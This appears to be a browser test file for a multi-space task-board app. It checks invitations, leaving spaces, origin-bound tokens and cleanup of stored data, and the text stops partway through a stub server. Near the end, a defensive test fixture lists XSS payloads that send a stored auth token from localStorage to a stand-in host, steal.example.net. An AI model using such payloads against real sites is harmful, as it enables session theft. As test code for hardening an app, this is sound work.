import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { DOOR, serveFront } from "./front-stage.mjs";
import { launch } from "./sheet-stage.mjs";

const ADA = { name: "Ada Lovelace", email: "ada@example.com", username: "ada.lovelace" };
const GRACE = { name: "Grace Hopper", email: "grace@example.com", username: "grace.hopper" };
const NORTH = { handle: "northwind", slug: "northwind", name: "Northwind", url: "https://99.example.com/_p99/" };
const LAB = { handle: "lab", slug: "lab", name: "Ada Lab", url: "https://lab.example.com/_p99/" };
const GLOBEX = { handle: "globex", slug: "globex", name: "Globex", url: "https://board.globex.example/_p99/", linked: true, version: "1.8.11" };
const INITECH = { handle: "initech", name: "Initech", url: "https://p99.initech.example/_p99/" };
const INITECH_LISTED = { ...INITECH, slug: "initech", linked: true, version: "1.8.11" };
const LANES = [["new", "New"], ["planned", "Planned"], ["in-progress", "In progress"], ["validating", "Validating"], ["releasing", "Releasing"], ["done", "Done", true]].map(([word, label, closes = false]) => ({ word, label, closes }));
const PROJECTS = ["Checkout", "Catalog"];
const AT = "2026-12-01T09:00:00.000Z";
const CORS = { "access-control-allow-origin": DOOR, "access-control-allow-headers": "authorization, content-type, x-p99-app, accept", "access-control-allow-methods": "GET, POST, PUT, PATCH, DELETE" };
const bound = (token, url) => JSON.stringify({ t: token, o: new URL(url).origin });

function cards(prefix, name) {
  return Array.from({ length: 4 }, (_, i) => {
    const n = i + 1, lane = LANES[i % 3];
    return {
      key: `${prefix}-${n}`, kind: "task", project: PROJECTS[n % 2], mark: null, status: lane.word, label: lane.label, lane: n, title: `${name} card ${n}`, assignee: [ADA, GRACE][n % 2].username, due: null,
      order: String(n / 1000).padEnd(6, "0"), changed_at: AT, done_at: null, changed_by: { name: GRACE.name, username: GRACE.username, agent: false, via: null },
    };
  });
}

function plain(space, path) {
  const route = new URL(path, "https://stub").pathname.replace(/^\/_p99\/api/, "");
  const prefix = space.handle.slice(0, 3).toUpperCase();
  if (route === "/me") return { ...ADA, role: "owner", manager: true, version: "draft" };
  if (route === "/board") return { board: { lanes: LANES }, cards: cards(prefix, space.name), projects: PROJECTS, tints: [null, null], actives: [true, true], cursor: "c1" };
  if (route === "/people") return { people: [{ ...ADA, role: "owner", avatar: null, projects: null }, { ...GRACE, role: "editor", avatar: null, projects: null }] };
  if (route === "/stream-ticket") return { ticket: "live-ticket" };
  if (route === "/space") return { space: { slug: space.handle, name: space.name }, projects: PROJECTS.map((name) => ({ name, open: 3, closed: 0 })) };
  if (route.startsWith("/issues/")) return { issue: { ...cards(prefix, space.name)[0], key: decodeURIComponent(route.split("/")[2]), body: "A card.", comments: [], events: [] } };
  return {};
}

let browser;
before(async () => { browser = await launch(); });
after(() => browser && browser.close());

async function open(o = {}) {
  const st = { spaces: o.spaces || [], invites: o.invites || [], declined: o.declined || [], answers: o.answers || {}, sockets: o.sockets || {}, refused: new Set(), capped: !!o.capped, lists: { full: 0, same: 0 } };
  const ctx = await browser.newContext({ viewport: o.viewport || { width: 1280, height: 900 }, deviceScaleFactor: 1, colorScheme: "light" });
  await ctx.addInitScript(([tokens, signedOut]) => {
    const s = Element.prototype.attachShadow;
    Element.prototype.attachShadow = function (init) { return s.call(this, { ...init, mode: "open" }); };
    if (sessionStorage.getItem("seeded")) return;
    sessionStorage.setItem("seeded", "1");
    localStorage.setItem("p99:look", "light");
    localStorage.setItem("p99:ribbon", "off");
    if (!signedOut) localStorage.setItem("p99:door", JSON.stringify({ token: "door-token", email: "ada@example.com" }));
    for (const [handle, value] of Object.entries(tokens)) localStorage.setItem("p99:door:" + handle, value);
  }, [o.tokens || {}, !!o.signedOut]);
  const page = await ctx.newPage();
  if (o.clock) await page.clock.install({ time: new Date("2026-12-23T09:00:00Z") });
  const errors = [];
  const sent = [];
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("dialog", (d) => { errors.push("dialog: " + d.message()); d.dismiss().catch(() => {}); });
  page.on("websocket", (ws) => sent.push({ method: "WS", url: ws.url(), origin: new URL(ws.url()).origin.replace(/^ws/, "http"), auth: "", body: null }));
  await page.routeWebSocket(/\/_p99\/api\/stream/, (ws) => {
    const origin = new URL(ws.url()).origin.replace(/^ws/, "http");
    ws.onMessage((m) => { if (m === "ping") ws.send("pong"); });
    for (const ev of st.sockets[origin] || []) ws.send(JSON.stringify(ev));
  });
  await page.route("**/*", (route) => {
    const req = route.request();
    const url = new URL(req.url());
    const body = (() => { try { return JSON.parse(req.postData() || "null"); } catch (e) { return null; } })();
    const json = (status, value) => route.fulfill({ status, headers: { ...CORS, "content-type": "application/json" }, body: JSON.stringify(value) });
    if (url.origin !== DOOR) {
      if (req.method() !== "OPTIONS") sent.push({ method: req.method(), url: req.url(), origin: url.origin, auth: req.headers().authorization || "", body });
      if (req.method() === "OPTIONS") return route.fulfill({ status: 204, headers: CORS });
      const space = st.spaces.find((s) => { try { return new URL(s.url).origin === url.origin; } catch (e) { return false; } });
      if (!space || url.protocol !== "https:") return route.fulfill({ status: 404, body: "" });
      if (st.refused.has(url.origin)) return json(401, { error: "sign in again" });
      if (url.pathname === "/_p99/app/session") return json(200, { token: "fresh-" + space.handle, email: ADA.email, name: ADA.name, role: "editor" });
      const answer = st.answers[url.origin];
      return json(200, req.method() === "GET" || url.pathname.endsWith("/stream-ticket") ? (answer ? answer(url.pathname + url.search) : plain(space, url.pathname + url.search)) : { ok: true });
    }
    if (url.pathname.startsWith("/id/api/")) sent.push({ method: req.method(), url: req.url(), origin: url.origin, auth: req.headers().authorization || "", body, tag: req.headers()["if-none-match"] || "" });
    if (url.pathname === "/id/api/spaces") {
      const listed = JSON.stringify({ email: ADA.email, spaces: st.spaces, invites: st.invites, ...(st.declined.length ? { declined: st.declined } : {}) });
      const tag = `"${createHash("sha256").update(listed).digest("hex").slice(0, 24)}"`;
      if (req.headers()["if-none-match"] === tag) {
        st.lists.same += 1;
        return route.fulfill({ status: 304, headers: { etag: tag, "cache-control": "no-store" } });
      }
      st.lists.full += 1;
      return route.fulfill({ status: 200, headers: { ...CORS, "content-type": "application/json", etag: tag, "cache-control": "no-store" }, body: listed });
    }
    if (url.pathname === "/id/api/code" && req.method() === "POST") return json(202, st.capped ? { sent: true, capped: true } : { sent: true });
    if (url.pathname === "/id/api/accept" && req.method() === "POST") {
      const from = st.invites.some((v) => body && v.handle === body.handle) ? st.invites : st.declined;
      const at = from.findIndex((v) => body && v.handle === body.handle);
      if (at < 0) return json(404, { error: "no invitation from that space waits for you" });
      const [taken] = from.splice(at, 1);
      const space = { ...taken, slug: taken.handle, linked: true, version: "1.8.11" };
      st.spaces.push(space);
      return json(200, { accepted: true, space });
    }
    if (url.pathname === "/id/api/decline" && req.method() === "POST") {
      st.invites = st.invites.filter((v) => !(body && v.handle === body.handle));
      for (const v of st.spaces) if (body && v.linked === true && v.handle === body.handle) st.declined.push({ handle: v.handle, name: v.name, url: v.url });
      st.spaces = st.spaces.filter((v) => !(body && v.linked === true && v.handle === body.handle));
      return json(200, { declined: true, handle: body && body.handle });
    }
    if (url.pathname === "/id/api/prefs") return json(200, { prefs: {} });
    if (url.pathname === "/id/api/profile") return json(200, { profile: { ...ADA, chosen: true } });
    if (/^\/[a-z0-9-]+(\/[A-Za-z]+-\d+)?\/?$/.test(url.pathname)) return serveFront(route, new URL(DOOR + "/"));
    return serveFront(route, url);
  });
  await page.goto(DOOR + (o.path || "/"));
  return { ctx, page, errors, sent, st };
}

const screen = (page, name) => page.waitForFunction((n) => document.getElementById("app").dataset.screen === n && !document.querySelector(".app-wait"), name, { timeout: 30000 });
const onBoard = (page, least = 3) => page.waitForFunction((n) => {
  const r = document.querySelector("p99-root.app-board")?.shadowRoot;
  return document.getElementById("app").dataset.screen === "board" && r && r.querySelectorAll(".p99-board.is-open .p99-card").length >= n;
}, least, { timeout: 30000 });
const stored = (page) => page.evaluate(() => Object.fromEntries(Object.keys(localStorage).filter((k) => k.startsWith("p99:door:")).map((k) => [k.slice(9), localStorage.getItem(k)])));
const shelfKeys = (page) => page.evaluate(() => new Promise((ok) => {
  const r = indexedDB.open("p99-boards", 1);
  r.onupgradeneeded = () => r.result.createObjectStore("b");
  r.onerror = () => ok([]);
  r.onsuccess = () => {
    const k = r.result.transaction("b", "readonly").objectStore("b").getAllKeys();
    k.onsuccess = () => { r.result.close(); ok(k.result.map(String)); };
  };
}));
const shelfPeople = (page) => page.evaluate(() => new Promise((ok) => {
  const r = indexedDB.open("p99-boards", 1);
  r.onupgradeneeded = () => r.result.createObjectStore("b");
  r.onerror = () => ok(null);
  r.onsuccess = () => {
    const g = r.result.transaction("b", "readonly").objectStore("b").get("~people");
    g.onsuccess = () => { r.result.close(); ok(g.result && Array.isArray(g.result.people) ? g.result.people.map((p) => p.space) : null); };
  };
}));
async function until(what, check, ms = 15000) {
  const end = Date.now() + ms;
  for (;;) {
    if (await check()) return;
    if (Date.now() > end) throw new Error("waited " + ms + " ms for " + what);
    await new Promise((ok) => setTimeout(ok, 100));
  }
}
const outside = (t) => t.sent.filter((s) => s.origin !== DOOR);

function model(page) {
  return page.evaluate(() => {
    const card = document.querySelector(".front-spaces");
    const box = card.querySelector(".front-invites");
    const list = card.querySelector(".front-list");
    return {
      apart: !!box && !!list && !list.contains(box) && !box.contains(list),
      first: !!box && !!list && !!(box.compareDocumentPosition(list) & Node.DOCUMENT_POSITION_FOLLOWING),
      title: box ? box.querySelector("h2").textContent : null,
      invites: box ? [...box.querySelectorAll(".front-invite")].map((li) => ({
        handle: li.dataset.handle,
        lines: [...li.querySelector(".front-invite-at").children].map((e) => [e.tagName, e.textContent]),
        buttons: [...li.querySelectorAll("button")].map((b) => b.textContent).sort(),
        fields: li.querySelectorAll("input, textarea, select").length,
        links: li.querySelectorAll("a").length,
      })) : [],
      boxFields: box ? box.querySelectorAll("input, textarea, select, a").length : 0,
      spaces: list ? [...list.querySelectorAll(".front-space")].map((a) => ({ handle: a.dataset.handle, name: a.querySelector("b").textContent, at: a.querySelector("small")?.textContent, state: a.querySelector(".front-space-state").textContent, href: a.getAttribute("href") })) : [],
    };
  });
}

test("an invitation is drawn apart, above the list, address first and name second, with Accept and Decline and no code field, and every listed space shows its address", async () => {
  const t = await open({ spaces: [NORTH, GLOBEX], invites: [INITECH] });
  try {
    await screen(t.page, "spaces");
    const m = await model(t.page);
    assert.equal(m.apart, true);
    assert.equal(m.first, true, "the invitations come before the list");
    assert.equal(m.title, "Invitations");
    assert.deepEqual(m.invites, [{ handle: "initech", lines: [["B", "p99.initech.example"], ["SMALL", "Initech"]], buttons: ["Accept", "Decline"], fields: 0, links: 0 }]);
    assert.equal(m.boxFields, 0, "nothing in the block takes a code or opens the space");
    assert.deepEqual(m.spaces, [
      { handle: "northwind", name: "Northwind", at: "99.example.com", state: "Enter its code", href: "/northwind" },
      { handle: "globex", name: "Globex", at: "board.globex.example", state: "Enter its code", href: "/globex" },
    ]);
    assert.deepEqual(outside(t), [], "no space was called to draw the list");
    await t.page.goto(DOOR + "/initech");
    await screen(t.page, "spaces");
    assert.equal(await t.page.locator(".front-join").count(), 0, "an invitation has no join screen");
    assert.deepEqual(outside(t), []);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("Accept posts the handle to /id/api/accept and the space moves into the list, where its join screen names the host that sent the code; Decline posts to /id/api/decline", async () => {
  const t = await open({ spaces: [NORTH], invites: [INITECH, { handle: "umbrella", name: "Umbrella", url: "https://p99.umbrella.example/_p99/" }] });
  try {
    await screen(t.page, "spaces");
    await t.page.locator('.front-invite[data-handle="initech"] button[data-act=accept]').click();
    await t.page.waitForSelector('.front-list .front-space[data-handle="initech"]');
    const posts = t.sent.filter((s) => s.method === "POST" && s.origin === DOOR);
    assert.deepEqual(posts.map((s) => [new URL(s.url).pathname, s.body, s.auth]), [["/id/api/accept", { handle: "initech" }, "Bearer door-token"]]);
    let m = await model(t.page);
    assert.deepEqual(m.invites.map((v) => v.handle), ["umbrella"]);
    assert.deepEqual(m.spaces.map((s) => [s.handle, s.at, s.state]), [["northwind", "99.example.com", "Enter its code"], ["initech", "p99.initech.example", "Enter its code"]]);
    await t.page.locator('.front-invite[data-handle="umbrella"] button[data-act=decline]').click();
    await t.page.waitForFunction(() => !document.querySelector(".front-invites"));
    assert.deepEqual(t.sent.filter((s) => s.method === "POST" && s.origin === DOOR).map((s) => [new URL(s.url).pathname, s.body]).at(-1), ["/id/api/decline", { handle: "umbrella" }]);
    m = await model(t.page);
    assert.deepEqual(m.spaces.map((s) => s.handle), ["northwind", "initech"]);
    assert.deepEqual(outside(t), [], "accepting and declining called no space");
    await t.page.locator('.front-space[data-handle="initech"]').click();
    await screen(t.page, "join");
    const join = await t.page.evaluate(() => ({ at: document.querySelector(".front-join-at").textContent, note: document.querySelector(".front-join .app-note").textContent }));
    assert.equal(join.at, "p99.initech.example");
    assert.match(join.note, /the code that p99\.initech\.example sent you/);
    await t.page.goto(DOOR + "/northwind");
    await screen(t.page, "join");
    const own = await t.page.evaluate(() => ({ at: document.querySelector(".front-join-at").textContent, note: document.querySelector(".front-join .app-note").textContent }));
    assert.equal(own.at, "99.example.com");
    assert.doesNotMatch(own.note, /sent you/);
    await t.page.goto(DOOR + "/initech");
    await screen(t.page, "join");
    await t.page.locator(".front-join input[name=code]").fill("example-code-for-ada");
    await t.page.locator(".front-join button[type=submit]").click();
    await onBoard(t.page, 3);
    const joined = outside(t).filter((s) => s.url.endsWith("/app/session"));
    assert.deepEqual(joined.map((s) => [s.origin, s.auth]), [["https://p99.initech.example", ""]]);
    assert.deepEqual(await stored(t.page), { initech: bound("fresh-initech", INITECH.url) });
    for (const s of outside(t)) assert.equal(s.origin, "https://p99.initech.example", s.url);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("Settings shows Leave only on a self-linked space; Cancel sends nothing, and Leave posts the handle to /id/api/decline and the space, its token and its shelf leave the browser", async () => {
  const t = await open({ path: "/?view=me", spaces: [NORTH, GLOBEX], tokens: { northwind: bound("token-north", NORTH.url), globex: bound("token-globex", GLOBEX.url) } });
  const rows = () => t.page.evaluate(() => [...document.querySelector("p99-root.app-board").shadowRoot.querySelectorAll(".srow[data-space]")].map((r) => [r.dataset.space, [...r.querySelectorAll("button")].map((b) => [b.textContent, b.getAttribute("aria-label")])]));
  const posts = () => t.sent.filter((s) => s.method === "POST" && s.origin === DOOR).map((s) => [new URL(s.url).pathname, s.body, s.auth]);
  try {
    await t.page.waitForFunction(() => document.querySelector("p99-root.app-board")?.shadowRoot?.querySelectorAll(".srow[data-space]").length === 2, null, { timeout: 30000 });
    await until("both boards on the shelf", async () => {
      const k = await shelfKeys(t.page);
      return k.some((x) => x.startsWith("globex|")) && k.some((x) => x.startsWith("northwind|"));
    });
    assert.deepEqual((await rows()).sort(), [["globex", [["Leave", "Leave board.globex.example"]]], ["northwind", []]]);
    await t.page.locator('.srow[data-space="globex"] button[data-leave]').click();
    await t.page.waitForSelector('.srow.space-sure[data-space="globex"]');
    assert.equal(await t.page.locator(".srow.space-sure .grow").textContent(), "Leave board.globex.example? It goes off your list here and in the app. To come back, open its link again, here or in the app.");
    assert.deepEqual((await rows()).find((r) => r[0] === "globex")[1].map((b) => b[0]), ["Leave", "Cancel"]);
    await t.page.locator('.srow.space-sure button[data-sure="cancel"]').click();
    await t.page.waitForSelector('.srow[data-space="globex"] button[data-leave]');
    assert.equal(await t.page.locator(".srow.space-sure").count(), 0);
    assert.deepEqual(posts(), [], "Cancel sent nothing");
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url), globex: bound("token-globex", GLOBEX.url) });
    await t.page.locator('.srow[data-space="globex"] button[data-leave]').click();
    await t.page.locator('.srow.space-sure button[data-sure="leave"]').click();
    await t.page.waitForFunction(() => !document.querySelector("p99-root.app-board").shadowRoot.querySelector('.srow[data-space="globex"]'), null, { timeout: 15000 });
    assert.deepEqual(posts(), [["/id/api/decline", { handle: "globex" }, "Bearer door-token"]]);
    assert.deepEqual(await rows(), [["northwind", []]]);
    const ended = outside(t).filter((x) => x.method === "POST" && x.url.endsWith("/app/signout"));
    assert.deepEqual(ended.map((x) => [x.url, x.auth]), [["https://board.globex.example/_p99/app/signout", "Bearer token-globex"]], "the space that was left is asked once, at its own address with its own token, to end the session");
    assert.ok(t.sent.findIndex((x) => x.url.endsWith("/id/api/decline")) < t.sent.indexOf(ended[0]), "the session ends after the shared sign-in took the space off the list");
    for (const x of outside(t)) assert.ok(x.origin === "https://board.globex.example" || !/token-globex/.test(x.auth + x.url + JSON.stringify(x.body)), x.url);
    await t.page.waitForFunction(() => [...document.querySelector("p99-root.app-board").shadowRoot.querySelectorAll(".toast")].some((n) => n.textContent === "Left board.globex.example."), null, { timeout: 15000 });
    await until("the shelf to lose globex", async () => !(await shelfKeys(t.page)).some((x) => x === "globex" || x.startsWith("globex|")));
    await until("the kept people to lose globex's", async () => !((await shelfPeople(t.page)) || []).includes("globex"));
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url) });
    t.sent.length = 0;
    await t.page.reload();
    await t.page.waitForFunction(() => document.querySelector("p99-root.app-board")?.shadowRoot?.querySelectorAll(".srow[data-space]").length === 1, null, { timeout: 30000 });
    for (const s of outside(t)) {
      assert.equal(s.origin, "https://99.example.com", s.url);
      assert.doesNotMatch(s.auth + s.url, /token-globex/);
    }
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("Leave still takes the space off the list when the space refuses or cannot be reached to end its session, and a space with no session is asked nothing", async () => {
  for (const how of ["refuses", "is gone"]) {
    const t = await open({ path: "/?view=me", spaces: [NORTH, GLOBEX], tokens: { northwind: bound("token-north", NORTH.url), globex: bound("token-globex", GLOBEX.url) } });
    try {
      await t.page.waitForFunction(() => document.querySelector("p99-root.app-board")?.shadowRoot?.querySelectorAll(".srow[data-space]").length === 2, null, { timeout: 30000 });
      await t.page.locator('.srow[data-space="globex"] button[data-leave]').click();
      await t.page.waitForSelector('.srow.space-sure[data-space="globex"]');
      if (how === "refuses") t.st.refused.add(new URL(GLOBEX.url).origin);
      else await t.page.route("https://board.globex.example/_p99/app/signout", (route) => route.abort("connectionrefused"));
      await t.page.locator('.srow.space-sure button[data-sure="leave"]').click();
      await t.page.waitForFunction(() => !document.querySelector("p99-root.app-board").shadowRoot.querySelector('.srow[data-space="globex"]'), null, { timeout: 15000 });
      await t.page.waitForFunction(() => !localStorage.getItem("p99:door:globex"), null, { timeout: 15000 });
      assert.deepEqual(t.sent.filter((s) => s.method === "POST" && s.origin === DOOR).map((s) => [new URL(s.url).pathname, s.body]), [["/id/api/decline", { handle: "globex" }]], how);
      assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url) }, how);
      await t.page.waitForFunction(() => [...document.querySelector("p99-root.app-board").shadowRoot.querySelectorAll(".toast")].some((n) => n.textContent === "Left board.globex.example."), null, { timeout: 15000 });
      assert.deepEqual(t.errors, [], how);
    } finally { await t.ctx.close(); }
  }
  const t = await open({ path: "/?view=me", spaces: [NORTH, GLOBEX], tokens: { northwind: bound("token-north", NORTH.url) } });
  try {
    await t.page.waitForFunction(() => document.querySelector("p99-root.app-board")?.shadowRoot?.querySelectorAll(".srow[data-space]").length === 2, null, { timeout: 30000 });
    await t.page.locator('.srow[data-space="globex"] button[data-leave]').click();
    await t.page.locator('.srow.space-sure button[data-sure="leave"]').click();
    await t.page.waitForFunction(() => !document.querySelector("p99-root.app-board").shadowRoot.querySelector('.srow[data-space="globex"]'), null, { timeout: 15000 });
    assert.deepEqual(outside(t).filter((x) => x.origin === "https://board.globex.example"), [], "a space this browser never joined is not called");
    assert.deepEqual(outside(t).filter((x) => x.url.endsWith("/app/signout")), []);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("a person who left a space comes back on the board by opening its link: the space is accepted again, the link's code joins it, and its board opens; a link to a space that never seated her accepts nothing", async () => {
  const t = await open({ path: "/?view=me", spaces: [NORTH, GLOBEX], tokens: { northwind: bound("token-north", NORTH.url), globex: bound("token-globex", GLOBEX.url) } });
  const accepts = () => t.sent.filter((s) => s.method === "POST" && s.origin === DOOR && new URL(s.url).pathname === "/id/api/accept").map((s) => s.body);
  try {
    await t.page.waitForFunction(() => document.querySelector("p99-root.app-board")?.shadowRoot?.querySelectorAll(".srow[data-space]").length === 2, null, { timeout: 30000 });
    await t.page.locator('.srow[data-space="globex"] button[data-leave]').click();
    await t.page.locator('.srow.space-sure button[data-sure="leave"]').click();
    await t.page.waitForFunction(() => !localStorage.getItem("p99:door:globex"), null, { timeout: 15000 });
    await until("the kept list to lose globex", async () => (await shelfKeys(t.page)).includes("~spaces") && !(await shelfKeys(t.page)).some((x) => x === "globex" || x.startsWith("globex|")));
    assert.deepEqual(t.st.declined.map((v) => v.handle), ["globex"]);
    assert.deepEqual(accepts(), []);

    await t.page.goto(DOOR + "/initech#p99=example-code-for-ada");
    await onBoard(t.page, 3);
    assert.deepEqual(accepts(), [], "a link to a space she never left accepts nothing");
    assert.equal(new URL(t.page.url()).pathname, "/");

    t.sent.length = 0;
    await t.page.goto(DOOR + "/globex#p99=example-code-for-ada");
    await onBoard(t.page, 3);
    assert.deepEqual(accepts(), [{ handle: "globex" }], "opening its link accepts the space she left, once");
    assert.equal(new URL(t.page.url()).hash, "", "the code leaves the address bar");
    const order = t.sent.filter((x) => x.method === "POST").map((x) => new URL(x.url).pathname).filter((x) => x === "/id/api/accept" || x === "/_p99/app/session");
    assert.deepEqual(order, ["/id/api/accept", "/_p99/app/session"], "the space is joined only after the shared sign-in lists it again");
    assert.deepEqual(outside(t).filter((x) => x.url.endsWith("/app/session")).map((x) => x.body), [{ code: "example-code-for-ada" }], "the code goes to the space alone");
    for (const x of t.sent.filter((x) => x.origin === DOOR)) assert.doesNotMatch(x.url + JSON.stringify(x.body), /example-code-for-ada/, "the code never goes to the shared sign-in");
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url), globex: bound("fresh-globex", GLOBEX.url) });
    assert.deepEqual(outside(t).filter((s) => s.url.endsWith("/app/session")).map((s) => [s.origin, s.auth]), [["https://board.globex.example", ""]]);
    assert.deepEqual(t.st.spaces.map((s) => s.handle), ["northwind", "globex"]);
    assert.deepEqual(t.st.declined, []);
    await t.page.goto(DOOR + "/?view=me");
    await t.page.waitForFunction(() => document.querySelector("p99-root.app-board")?.shadowRoot?.querySelectorAll(".srow[data-space]").length === 2, null, { timeout: 30000 });
    assert.ok(await t.page.locator('.srow[data-space="globex"] button[data-leave]').count(), "the space is back in her list, with Leave");
    assert.deepEqual(accepts(), [{ handle: "globex" }]);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("a token kept for acme at one origin is not sent when the list gives acme at another, and is removed", async () => {
  const there = { handle: "acme", slug: "acme", name: "Acme", url: "https://b.example.com/_p99/", linked: true, version: "1.8.11" };
  const t = await open({ spaces: [there], tokens: { acme: bound("token-from-a", "https://a.example.com/_p99/") } });
  try {
    await screen(t.page, "spaces");
    assert.deepEqual(await stored(t.page), {});
    assert.deepEqual((await model(t.page)).spaces.map((s) => [s.handle, s.at, s.state]), [["acme", "b.example.com", "Enter its code"]]);
    await t.page.goto(DOOR + "/acme");
    await screen(t.page, "join");
    for (const s of t.sent) assert.doesNotMatch(s.auth + " " + s.url + " " + JSON.stringify(s.body), /token-from-a/, s.url);
    assert.deepEqual(outside(t), []);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
  const old = await open({ spaces: [there], tokens: { acme: "token-with-no-origin" } });
  try {
    await screen(old.page, "spaces");
    assert.deepEqual(await stored(old.page), {}, "a token with no origin is never taken for a self-linked space");
    assert.deepEqual(outside(old), []);
  } finally { await old.ctx.close(); }
  const own = await open({ spaces: [NORTH], tokens: { northwind: "token-with-no-origin" } });
  try {
    await onBoard(own.page, 3);
    assert.deepEqual(await stored(own.page), { northwind: bound("token-with-no-origin", NORTH.url) }, "an own space's older token is kept, now with its origin");
    for (const s of outside(own)) assert.equal(s.origin, "https://99.example.com", s.url);
  } finally { await own.ctx.close(); }
});

test("a handle that left the list loses its token and its shelf", async () => {
  const t = await open({ spaces: [NORTH, LAB], tokens: { northwind: bound("token-north", NORTH.url), lab: bound("token-lab", LAB.url) } });
  try {
    await onBoard(t.page, 6);
    await until("both boards on the shelf", async () => {
      const k = await shelfKeys(t.page);
      return k.includes("lab") && k.some((x) => x.startsWith("lab|")) && k.some((x) => x.startsWith("northwind|"));
    });
    await until("the people of both spaces on the shelf", async () => ((await shelfPeople(t.page)) || []).includes("lab"));
    t.st.spaces = [NORTH];
    t.sent.length = 0;
    await t.page.reload();
    await t.page.waitForFunction(() => !localStorage.getItem("p99:door:lab"), null, { timeout: 15000 });
    await onBoard(t.page, 3);
    await until("the shelf to lose lab", async () => !(await shelfKeys(t.page)).some((x) => x === "lab" || x.startsWith("lab|")));
    await until("the kept people to lose lab's", async () => !((await shelfPeople(t.page)) || []).includes("lab"));
    assert.ok(((await shelfPeople(t.page)) || []).includes("northwind"), "the people of the space still listed stay");
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url) });
    const keys = await shelfKeys(t.page);
    assert.ok(keys.includes("northwind") && keys.includes("~spaces"), keys.join(","));
    t.sent.length = 0;
    await t.page.reload();
    await onBoard(t.page, 3);
    for (const s of outside(t)) {
      assert.equal(s.origin, "https://99.example.com", s.url);
      assert.doesNotMatch(s.auth + s.url, /token-lab/);
    }
    assert.equal(await t.page.evaluate(() => [...document.querySelector("p99-root.app-board").shadowRoot.querySelectorAll(".p99-card")].some((c) => /^LAB-/.test(c.dataset.key))), false);
    t.st.spaces = [];
    await t.page.reload();
    await screen(t.page, "spaces");
    await until("the kept people to go with the last space", async () => (await shelfPeople(t.page)) === null);
    assert.deepEqual(await stored(t.page), {});
    assert.deepEqual((await shelfKeys(t.page)).filter((k) => k !== "~spaces"), []);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("a space that ends the session loses its token, its shelf and its kept people, and the other space keeps its own", async () => {
  const t = await open({ spaces: [NORTH, LAB], tokens: { northwind: bound("token-north", NORTH.url), lab: bound("token-lab", LAB.url) } });
  try {
    await onBoard(t.page, 6);
    await until("both boards and their people on the shelf", async () => {
      const k = await shelfKeys(t.page), p = (await shelfPeople(t.page)) || [];
      return k.some((x) => x.startsWith("lab|")) && k.some((x) => x.startsWith("northwind|")) && p.includes("lab") && p.includes("northwind");
    });
    t.st.refused.add(new URL(LAB.url).origin);
    await t.page.reload();
    await t.page.waitForFunction(() => !localStorage.getItem("p99:door:lab"), null, { timeout: 15000 });
    await until("the shelf to lose lab and its people", async () => !(await shelfKeys(t.page)).some((x) => x === "lab" || x.startsWith("lab|")) && !((await shelfPeople(t.page)) || []).includes("lab"));
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url) });
    assert.ok(((await shelfPeople(t.page)) || []).includes("northwind"));
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

const BIG = "A".repeat(20000);
const STEAL = "https://steal.example.net/";
const NASTY = [
  `<img src=x onerror="window.pwned=1;fetch('${STEAL}'+localStorage['p99:door:northwind'])">`,
  `<script>window.pwned=1;fetch('${STEAL}'+localStorage.getItem('p99:door:northwind'))</script>`,
  `"><svg onload="window.pwned=1"><a href="javascript:window.pwned=1">open</a>`,
  "javascript:window.pwned=1",
  `<iframe src="javascript:window.pwned=1"></iframe><style>@import url(${STEAL}css);</style>`,
];

function hostile(path) {
  const route = new URL(path, "https://stub").pathname.replace(/^\/_p99\/api/, "");
  const who = (n) => ({ name: NASTY[n % NASTY.length], email: NASTY[3], username: n % 2 ? NASTY[3] : "ada.lovelace", role: "owner", avatar: n % 2 ? "https://99.example.com/_p99/api/avatars/ada" : NASTY[3], picture: STEAL + "p.png", url: NASTY[3], projects: [NASTY[0], BIG], space: "northwind" });
  if (route === "/me") return { ...who(0), manager: true, version: NASTY[1], space: "northwind", url: "https://99.example.com/_p99/", token: "x" };
  if (route === "/board") {
    const list = NASTY.map((text, i) => ({
      key: i === 0 ? "northwind/NOR-1" : i === 1 ? NASTY[2] : `EVL-${i}`, kind: i === 2 ? NASTY[0] : "task", project: i % 2 ? NASTY[0] : BIG, mark: i % 2 ? NASTY[3] : null, status: LANES[i % 3].word, label: NASTY[i % NASTY.length], lane: i + 1,
      title: i === 4 ? BIG : text, assignee: i % 2 ? who(i) : NASTY[3], due: NASTY[3], order: String((i + 1) / 1000).padEnd(6, "0"), changed_at: AT, done_at: null, space: "northwind", spaceName: "Northwind", spaceSlug: "northwind",
      changed_by: { name: NASTY[0], username: NASTY[3], agent: true, via: NASTY[2] }, link: NASTY[3], url: "https://99.example.com/_p99/api/board", picture: STEAL + "c.png", pinned: true, mention: true,
    }));
    return {
      board: { lanes: LANES.map((l, i) => ({ ...l, label: i === 1 ? NASTY[0] : l.label })) }, cards: list, projects: [NASTY[0], BIG, NASTY[3], "Checkout"], tints: [NASTY[3], 99999, null, null], actives: [NASTY[3], AT, AT, AT], archived: [NASTY[3]], cursor: NASTY[1],
      mentioned: ["northwind/NOR-1", "EVL-2"], asks: { "EVL-2": NASTY[0], "northwind/NOR-1": NASTY[3] }, pins: { "EVL-3": NASTY[0] }, seen: ["northwind/NOR-1"], due: ["EVL-2"], today: NASTY[3],
      done: { count: 9, q: NASTY[0], groups: [{ label: NASTY[0], count: 3, cards: [], space: "northwind" }] }, away: [{ space: "northwind", name: NASTY[0], why: NASTY[1] }],
    };
  }
  if (route === "/people") return { people: [who(0), who(1), who(2), who(3)] };
  if (route === "/stream-ticket") return { ticket: "evil-ticket", version: NASTY[1], url: "wss://99.example.com/_p99/api/stream" };
